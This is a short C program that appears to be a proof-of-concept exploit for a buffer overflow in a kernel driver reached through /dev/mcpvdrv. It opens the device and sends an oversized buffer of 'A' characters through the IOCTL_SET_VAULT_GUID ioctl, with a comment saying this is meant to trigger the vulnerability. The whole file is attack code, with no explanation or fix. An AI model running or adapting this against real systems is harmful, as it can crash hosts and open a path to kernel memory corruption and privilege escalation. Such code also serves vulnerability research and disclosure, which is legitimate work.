#include <stdio.h>
#include <fcntl.h>
#include <sys/ioctl.h>
#include <string.h>
#include <unistd.h>

#define DEVICE_PATH "/dev/mcpvdrv"
#define IOCTL_SET_VAULT_GUID _IOW('M', 1, char *)

int main() {
    int fd = open(DEVICE_PATH, O_RDWR);
    if (fd < 0) {
        perror("Failed to open device");
        return 1;
    }

    char long_guid[32]; // Exceeding the buffer size
    memset(long_guid, 'A', sizeof(long_guid));

    // Attempt to trigger the vulnerability
    if (ioctl(fd, IOCTL_SET_VAULT_GUID, long_guid) < 0) {
        perror("IOCTL failed");
    }

    close(fd);
    return 0;
}
